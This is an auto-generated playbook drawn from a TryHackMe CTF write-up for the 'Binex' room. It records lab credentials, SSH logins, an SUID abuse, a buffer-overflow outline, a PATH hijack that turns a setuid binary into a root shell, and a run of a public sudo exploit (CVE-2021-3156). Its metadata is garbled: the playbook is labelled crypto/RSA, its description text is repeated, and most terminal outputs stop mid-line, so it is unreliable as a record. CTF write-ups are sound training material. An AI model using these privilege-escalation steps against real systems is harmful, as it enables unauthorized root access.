# Binex

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-63B8DB492E2B1B88`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Binex.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Binex.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Start Machine Enumerate the machine and get an interactive shell. Exploit an SUID bit file, use GNU debugger to take advantage of a buffer overflow and gain root access by PATH manipulation. There are more points up for grabs in this room. Answer the questions below What are the login credential for initial access. Answer format should be in username:password Hint 1: RID range 1000-1003 Hint 2: The longest username has the unsecure password. tryhackme:thebest*

## Concept

Start Machine Enumerate the machine and get an interactive shell. Exploit an SUID bit file, use GNU debugger to take advantage of a buffer overflow and gain root access by PATH manipulation. There are more points up for grabs in this room. Answer the questions below What are the login credential for initial access. Answer format should be in username:password Hint 1: RID range 1000-1003 Hint 2: The longest username has the unsecure password. tryhackme:thebest*

## Objective

Reproduce the documented solution for Binex and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Gain initial access
- SUID :: Binary 1
- Buffer Overflow :: Binary 2
- PATH Manipulation :: Binary 3

## Tools

nmap, wget, python, gdb, file, hydra, git, smbclient, impacket

## Phases

### exploitation: Gain initial access

Start Machine Enumerate the machine and get an interactive shell. Exploit an SUID bit file, use GNU debugger to take advantage of a buffer overflow and gain root access by PATH manipulation. There are more points up for grabs in this room. Answer the questions below What are the login credential for initial access. Answer format should be in username:password Hint 1: RID range 1000-1003 Hint 2: The longest username has the unsecure password. tryhackme:thebest*

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
🌍HACK THE PLANET🌍

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:139
Open {target_ip}:445
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times may

### privilege_escalation: SUID :: Binary 1

Read the flag.txt from des's home directory. Answer the questions below [+100 Points] What is the contents of /home/des/flag.txt? File permission is all you need.. Setuid... <REDACTED_FLAG>*

**Expected:** ┌──(kali㉿kali)-[~/hackthebox]
└─$ ssh tryhackme@{target_ip}         
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:uYXD5exaqJ26dg+cKFTWylivPmAYK+5Eo9B2ur/LtBc.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
tryhackme@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 18.04.3 LTS (GNU/Linux 4.15.0-74-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Thu Jan 19 00:25:45 UTC 2023

  System load:  0.0                Processes:           92
  Usage of /:   21.9% of 19.56GB   Users logged in:     0
  Memory usage: 16%                IP address for eth0: {target_ip}
  Swap usage:   0%

 * Canonical Livepatch is available for installation.
   - Red

### analysis: Buffer Overflow :: Binary 2

Read the flag.txt from kel's home directory. If you are stuck, here are the hints for the exploit. Hint 1: Step to overflow 64-bits buffer Step 1: Generate a pattern, copy and paste this as input to the binary (use pattern_create.rb from Metasploit) Step 2: Read and copy the value from register RBP for the offset. Step 3: Calculate the offset. (use pattern_offset.rb from Metasploit) Step 4: Try control the register RIP with the following payload Junk*(offset value) + 8 bytes of dummy Step 5: Rea

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ ssh des@{target_ip}               
des@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 18.04.3 LTS (GNU/Linux 4.15.0-74-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Thu Jan 19 01:10:20 UTC 2023

  System load:  0.0                Processes:           99
  Usage of /:   22.0% of 19.56GB   Users logged in:     1
  Memory usage: 35%                IP address for eth0: {target_ip}
  Swap usage:   0%

 * Canonical Livepatch is available for installation.
   - Reduce system reboots and improve kernel security. Activate at:
     https://ubuntu.com/livepatch

59 packages can be updated.
0 updates are security updates.

Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings

Last login: Fri Jan 17 13:29:39 2020 from {target_ip}
des@THM_exploit:~$ ls
bof

### analysis: PATH Manipulation :: Binary 3

Get the root flag from the root directory. This will require you to understand how the PATH variable works. Answer the questions below [+250 Points] What is the contents of /root/root.txt? The true path leads you to the flag. <REDACTED_FLAG>* [[Jack]]

```text
kel:kelvin_74656d7065726174757265

┌──(kali㉿kali)-[~/Downloads]
└─$ ssh kel@{target_ip}
kel@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 18.04.3 LTS (GNU/Linux 4.15.0-74-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Fri Jan 20 03:51:22 UTC 2023

  System load:  0.0                Processes:           92
  Usage of /:   22.0% of 19.56GB   Users logged in:     0
  Memory usage: 15%                IP address for eth0: {target_ip}
  Swap usage:   0%

 * Canonical Livepatch is available for installation.
   - Reduce system reboots and improve kernel security. Activate at:
     https://ubuntu.com/livepatch

59 packages can be updated.
0 updates are security updates.

Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings

Last login: Fri Jan 17 13:33:55 2020 from {target_ip}
kel@THM_exploit:~$ ls
exe  exe.c  flag.txt
kel@THM_exploit:~$ cat exe.c
#include 

void main()
{
	setuid(0);
	setgid(0);
	system("ps");
}

kel@THM_exploit:~$ ./exe
  PID TTY          TIME CMD
 1559 pts/0    00:00:00 exe
 1560 pts/0    00:00:00 sh
 1561 pts/0    00:00:00 ps

kel@THM_exploit:~$ cp /bin/sh /tmp/ps
kel@THM_exploit:~$ cd /tmp
kel@THM_exploit:/tmp$ ls
ps
systemd-private-9c5ca549763e4dc08ac1049864de27ef-systemd-resolved.service-KG4AUS
systemd-private-9c5ca549763e4dc08ac1049864de27ef-systemd-timesyncd.service-xZk819

kel@THM_exploit:/tmp$ echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
kel@THM_exploit:/tmp$ export PATH=/tmp:$PATH
kel@THM_exploit:/tmp$ echo $PATH
/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
kel@THM_exploit:/tmp$ cd /home/kel
kel@THM_exploit:~$ ls
exe  exe.c  flag.txt
kel@THM_exploit:~$ ./exe
# whoami
root
# cd /root
# ls
root.txt
# cat root.txt
The flag: <REDACTED_FLAG>. 
Also, thank you for your participation.

The room is built with love. DesKel out.

# gcc -std=c99 -o sudo-hax-me-a-sandwich hax.c
# chmod +x sudo-hax-me-a-sandwich
# ./sudo-hax-me-a-sandwich

** CVE-2021-3156 PoC by blasty 

  usage: ./sudo-hax-me-a-sandwich 

  available targets:
  ------------------------------------------------------------
    0) Ubuntu 18.04.5 (Bionic Beaver) - sudo 1.8.21, libc-2.27
    1) Ubuntu 20.04.1 (Focal Fossa) - sudo 1.8.31, libc-2.31
    2) Debian 10.0 (Buster) - sudo 1.8.27, libc-2.28
  ------------------------------------------------------------

  manual mode:
    ./sudo-hax-me-a-sandwich    

# ./sudo-hax-me-a-sandwich 0

** CVE-2021-3156 PoC by blasty 

using target: Ubuntu 18.04.5 (Bionic Beaver) - sudo 1.8.21, libc-2.27 ['/usr/bin/sudoedit'] (56, 54, 63, 212)
** pray for your rootshell.. **
Error opening terminal: unknown.
sudoedit: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\ unchanged
sudoedit: \ unchanged
sudoedit: BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB\ unchanged
```

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Binex.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Binex.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
